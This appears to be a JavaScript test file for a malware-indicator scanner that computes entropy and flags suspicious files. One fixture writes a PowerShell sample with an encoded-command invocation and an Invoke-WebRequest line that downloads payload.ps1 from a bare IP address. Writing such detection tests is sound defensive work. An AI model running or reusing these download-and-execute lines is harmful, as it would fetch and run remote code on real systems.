import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { describe, it } from "node:test";
import { computeEntropy, inspectFile } from "../src/analyzer.js";

describe("binary-behavior-inspector", () => {
  it("computes zero entropy for uniform buffers and higher entropy for mixed data", () => {
    assert.equal(computeEntropy(Buffer.alloc(64, 0x41)), 0);
    assert.ok(computeEntropy(Buffer.from("abcdef0123456789!@#$%^&*()")) > 3.5);
  });

  it("flags suspicious indicators and extracts URLs/IPs safely", () => {
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "bbi-"));
    const sample = path.join(tmp, "suspicious.ps1");
    fs.writeFileSync(
      sample,
      "powershell -EncodedCommand SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0AA==\nInvoke-WebRequest http://185.220.101.4/payload.ps1\n",
      "utf8"
    );

    const report = inspectFile(sample);
    assert.equal(report.riskLevel, "HIGH");
    assert.ok(report.indicators.length >= 2);
    assert.deepEqual(report.ips, ["185.220.101.4"]);
    assert.deepEqual(report.urls, ["http://185.220.101.4/payload.ps1"]);
  });
});
